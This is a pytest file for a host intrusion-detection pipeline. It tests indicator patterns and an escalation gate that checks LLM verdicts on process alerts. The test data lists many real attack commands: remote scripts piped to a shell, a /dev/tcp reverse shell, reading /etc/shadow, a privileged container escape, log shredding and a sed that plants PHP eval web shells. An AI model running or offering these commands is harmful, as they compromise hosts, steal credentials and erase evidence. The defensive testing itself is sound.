"""Tests for the deterministic indicators and the escalation gate.

The corpus pairs read-only inspection that quotes attacker vocabulary against
the mutations that actually compromise a host: the first must match nothing, the
second must match.
"""

import pytest

from src.indicators import (
    DEFAULT_CRITICAL_INDICATORS,
    DEFAULT_REVIEW_INDICATORS,
    INDICATOR_PATTERNS,
    match_indicators,
    parse_critical_indicators,
)
from src.pipeline import _apply_escalation_gate, _command_of, _seen_days_of

# Fetches to a loopback host: local API reads, not downloads from a remote host.
LOOPBACK_FETCHES = [
    "/usr/bin/docker exec prometheus wget -qO- http://localhost:9090/api/v1/query?query=up",
    "curl -s http://127.0.0.1:6333/collections",
    "wget -qO- http://[::1]:9090/metrics",
    "curl -s http://0.0.0.0:8080/health",
]

# Read-only inspection and routine administration, however long the text looks.
BENIGN_COMMANDS = [
    """/usr/bin/bash -c 'WP=/var/www/html/site
echo "=== PHP files inside uploads/ ==="
find $WP/wp-content/uploads -iname "*.php*" 2>/dev/null
echo "=== Suspicious code patterns across the webroot ==="
grep -rIl --include="*.php" -E "eval\\(|base64_decode\\(|shell_exec\\(" $WP | head -50'""",
    """/usr/bin/bash -c 'find /var/www/html -iname "*.php" -mtime -60 """
    """-printf "%TY-%Tm-%Td %p\\n" 2>/dev/null | sort | tail -100'""",
    """/usr/bin/bash -c 'find /var/www/html -name "*.php" -exec md5sum {} \\; | sort'""",
    """/usr/bin/grep -E "downloads/base64|\\.\\./" /var/log/nginx/access.log | tail -200""",
    "/usr/bin/docker ps -a",
    "/usr/bin/systemctl status nginx",
    "/usr/bin/journalctl -u nginx --since '1 hour ago' --no-pager",
]

# Each attack paired with the indicator it must match.
ATTACK_COMMANDS = [
    ("/usr/bin/chmod u+s /bin/bash", "setuid_bit"),
    ("/usr/bin/chmod 4755 /tmp/sh", "setuid_bit"),
    ("/usr/bin/bash -c echo /tmp/libhook.so > /etc/ld.so.preload", "preload_hijack"),
    ("/usr/sbin/iptables -F", "firewall_disabled"),
    ("/usr/sbin/ufw disable", "firewall_disabled"),
    ("/usr/bin/curl -s http://malicious.example/x.sh | bash", "pipe_to_interpreter"),
    ("/usr/bin/wget -qO- http://malicious.example/i.sh | sh", "remote_fetch"),
    ("/bin/bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "raw_socket_redirect"),
    ("/bin/sh -c 'echo ZXhhbXBsZQ== | base64 -d | sh'", "encoded_payload"),
    ("/bin/cat /etc/shadow", "credential_access"),
    ("/usr/bin/systemctl stop wazuh-agent", "security_tooling_disabled"),
    ("/usr/bin/docker run --rm --privileged -v /:/host alpine chroot /host sh",
     "container_escape"),
    ("/usr/sbin/usermod -aG sudo intruder", "privileged_account_config"),
    ("/usr/bin/shred -u /var/log/auth.log", "log_tampering"),
    ("""/usr/bin/bash -c 'find /var/www/html -name "*.php" -exec sed -i """
     """"s|<?php|<?php eval($_POST[0]);|" {} \\;'""", "destructive_file_write"),
    ("""/usr/bin/bash -c 'find /var/log -name "*.log" -mtime +0 -delete'""",
     "destructive_file_write"),
]


@pytest.mark.parametrize("command", BENIGN_COMMANDS)
def test_read_only_activity_matches_no_indicator(command: str) -> None:
    assert match_indicators(command) == []


@pytest.mark.parametrize("command", LOOPBACK_FETCHES)
def test_loopback_fetch_is_not_a_remote_fetch(command: str) -> None:
    assert "remote_fetch" not in match_indicators(command)


@pytest.mark.parametrize("command", [
    "curl -s http://malicious.example/x.sh | bash",
    "wget -qO- https://payload.example/i.sh | sh",
    "curl -o /tmp/p http://203.0.113.5/payload",
])
def test_external_fetch_still_matches_remote_fetch(command: str) -> None:
    assert "remote_fetch" in match_indicators(command)


@pytest.mark.parametrize("command,expected", ATTACK_COMMANDS)
def test_attack_matches_its_indicator(command: str, expected: str) -> None:
    assert expected in match_indicators(command)


@pytest.mark.parametrize("command", BENIGN_COMMANDS)
def test_gate_caps_a_shape_only_anomaly_at_suspicious(command: str) -> None:
    assert _apply_escalation_gate(
        "MALICIOUS", match_indicators(command), DEFAULT_CRITICAL_INDICATORS
    ) == "SUSPICIOUS"


@pytest.mark.parametrize("command,_expected", ATTACK_COMMANDS)
def test_gate_lets_a_confirmed_attack_through(command: str, _expected: str) -> None:
    assert _apply_escalation_gate(
        "MALICIOUS", match_indicators(command), DEFAULT_CRITICAL_INDICATORS
    ) == "MALICIOUS"


def test_gate_never_invents_an_escalation() -> None:
    """Matching an indicator is necessary, not sufficient: the LLM still decides."""
    indicators = match_indicators("/usr/bin/curl -s http://malicious.example/x.sh | bash")
    assert indicators
    for dismissed in ("SUSPICIOUS", "FALSE_POSITIVE"):
        assert _apply_escalation_gate(
            dismissed, indicators, DEFAULT_CRITICAL_INDICATORS
        ) == dismissed


@pytest.mark.parametrize("command", [
    "/usr/bin/systemctl stop wazuh-agent",  # security_tooling_disabled
    "/usr/bin/shred -u /var/log/auth.log",  # log_tampering
    "/bin/cat /etc/shadow",                 # credential_access
])
def test_gate_overrides_a_dismissed_critical_indicator(command: str) -> None:
    assert _apply_escalation_gate(
        "FALSE_POSITIVE", match_indicators(command), DEFAULT_CRITICAL_INDICATORS
    ) == "MALICIOUS"


def test_gate_leaves_non_critical_dismissals_alone() -> None:
    indicators = match_indicators("/usr/bin/apt-get install -y nginx")  # package_management
    assert indicators and not set(indicators) & DEFAULT_CRITICAL_INDICATORS
    assert _apply_escalation_gate(
        "FALSE_POSITIVE", indicators, DEFAULT_CRITICAL_INDICATORS
    ) == "FALSE_POSITIVE"


def test_empty_command_matches_nothing() -> None:
    assert match_indicators("") == []


def test_command_of_reads_the_anomaly_payload() -> None:
    alert = {"data": {"anomaly_detector": {"command": "  /usr/bin/docker ps  "}}}
    assert _command_of(alert) == "/usr/bin/docker ps"


@pytest.mark.parametrize("alert", [{}, {"data": {}}, {"data": {"anomaly_detector": {}}}])
def test_command_of_returns_empty_without_process_telemetry(alert: dict) -> None:
    assert _command_of(alert) == ""


def test_critical_indicators_default_when_unset() -> None:
    assert parse_critical_indicators(None) == DEFAULT_CRITICAL_INDICATORS


def test_critical_indicators_parse_from_a_configured_string() -> None:
    assert parse_critical_indicators("log_tampering, credential_access") == frozenset(
        {"log_tampering", "credential_access"}
    )


def test_unknown_critical_indicator_names_are_dropped() -> None:
    assert parse_critical_indicators("log_tampering,not_a_real_indicator") == frozenset(
        {"log_tampering"}
    )


def test_critical_indicators_are_all_known() -> None:
    assert DEFAULT_CRITICAL_INDICATORS <= set(INDICATOR_PATTERNS)


@pytest.mark.parametrize("command", [
    "/usr/bin/bash -c printf x > /etc/systemd/system/backdoor.timer",  # persistence_config
    "/usr/bin/tee -a /root/.ssh/authorized_keys",                       # privileged_account_config
    "/usr/bin/bash -i >& /dev/tcp/203.0.113.7/4444 0>&1",              # interactive_shell_spawn
])
def test_gate_keeps_a_dismissed_review_indicator_visible(command: str) -> None:
    assert _apply_escalation_gate(
        "FALSE_POSITIVE",
        match_indicators(command),
        DEFAULT_CRITICAL_INDICATORS,
        DEFAULT_REVIEW_INDICATORS,
    ) == "SUSPICIOUS"


def test_review_indicators_never_escalate_to_malicious() -> None:
    indicators = match_indicators("/usr/bin/crontab -l")
    assert _apply_escalation_gate(
        "SUSPICIOUS", indicators, DEFAULT_CRITICAL_INDICATORS, DEFAULT_REVIEW_INDICATORS
    ) == "SUSPICIOUS"


def test_review_indicators_leave_unrelated_dismissals_alone() -> None:
    indicators = match_indicators("/usr/bin/apt-get install -y nginx")
    assert _apply_escalation_gate(
        "FALSE_POSITIVE", indicators, DEFAULT_CRITICAL_INDICATORS, DEFAULT_REVIEW_INDICATORS
    ) == "FALSE_POSITIVE"


def test_review_indicator_set_is_configurable() -> None:
    assert parse_critical_indicators("persistence_config, nope", default=frozenset()) == {
        "persistence_config"
    }
    assert parse_critical_indicators(None, default=DEFAULT_REVIEW_INDICATORS) == (
        DEFAULT_REVIEW_INDICATORS
    )


@pytest.mark.parametrize("command", [
    "/usr/bin/chmod 644 /etc/nginx/nginx.conf",
    "/usr/bin/chmod 0755 /opt/app/run.sh",
    "/usr/bin/chmod -R u+rw /srv/data",
    "/usr/sbin/iptables -L -n",
])
def test_routine_permission_and_firewall_reads_are_not_flagged(command: str) -> None:
    flagged = set(match_indicators(command)) & {"setuid_bit", "firewall_disabled"}
    assert not flagged


@pytest.mark.parametrize("command", [
    "/usr/bin/python3 -I -",
    "/usr/bin/journalctl --vacuum-size=200M",
    "/usr/bin/journalctl --vacuum-time=2weeks",
])
def test_routine_maintenance_matches_no_indicator(command: str) -> None:
    assert match_indicators(command) == []


@pytest.mark.parametrize("command", [
    "journalctl --vacuum-time=1s",
    "journalctl --vacuum-size=5M",
    "journalctl --vacuum-files=1",
])
def test_wiping_the_journal_is_log_tampering(command: str) -> None:
    assert "log_tampering" in match_indicators(command)


def test_lowercase_interactive_flag_still_spawns_a_shell() -> None:
    assert "interactive_shell_spawn" in match_indicators("python3 -i")


def test_gate_trusts_a_dismissal_of_a_behaviour_seen_before() -> None:
    """A critical indicator the detector has already seen on earlier days is a
    review item when the LLM dismissed it, not an e-mail."""
    indicators = match_indicators("/usr/bin/shred -u /var/log/auth.log")
    assert _apply_escalation_gate(
        "FALSE_POSITIVE", indicators, DEFAULT_CRITICAL_INDICATORS, seen_days=7
    ) == "SUSPICIOUS"


@pytest.mark.parametrize("seen_days", [None, 0])
def test_gate_still_escalates_a_new_critical_behaviour(seen_days) -> None:
    indicators = match_indicators("/usr/bin/shred -u /var/log/auth.log")
    assert _apply_escalation_gate(
        "FALSE_POSITIVE", indicators, DEFAULT_CRITICAL_INDICATORS, seen_days=seen_days
    ) == "MALICIOUS"


@pytest.mark.parametrize("raw,expected", [("0", 0), (3, 3), ("3", 3), (None, None), ("x", None)])
def test_seen_days_of_tolerates_wazuh_string_coercion(raw, expected) -> None:
    alert = {"data": {"anomaly_detector": {"behaviour_seen_days": raw}}}
    assert _seen_days_of(alert) == expected


@pytest.mark.parametrize("command", [
    "journalctl --vacuum-time 1s",
    "journalctl --vacuum-files 1",
    "journalctl --vacuum-time='1s'",
    "journalctl --vacuum-time=1h",
    "journalctl --vacuum-size=10M",
])
def test_journal_wipe_variants_are_log_tampering(command: str) -> None:
    assert "log_tampering" in match_indicators(command)


@pytest.mark.parametrize("command", ["python -I -i", "python3 -u -i"])
def test_interactive_flag_after_other_flags_spawns_a_shell(command: str) -> None:
    assert "interactive_shell_spawn" in match_indicators(command)


def test_gate_needs_a_long_history_before_trusting_a_dismissal() -> None:
    indicators = match_indicators("/usr/bin/shred -u /var/log/auth.log")
    for seen in (1, 6):
        assert _apply_escalation_gate(
            "FALSE_POSITIVE", indicators, DEFAULT_CRITICAL_INDICATORS, seen_days=seen
        ) == "MALICIOUS"


@pytest.mark.parametrize("raw", [True, 0.5, -3, "1.5", ""])
def test_seen_days_of_rejects_malformed_values(raw) -> None:
    assert _seen_days_of({"data": {"anomaly_detector": {"behaviour_seen_days": raw}}}) is None
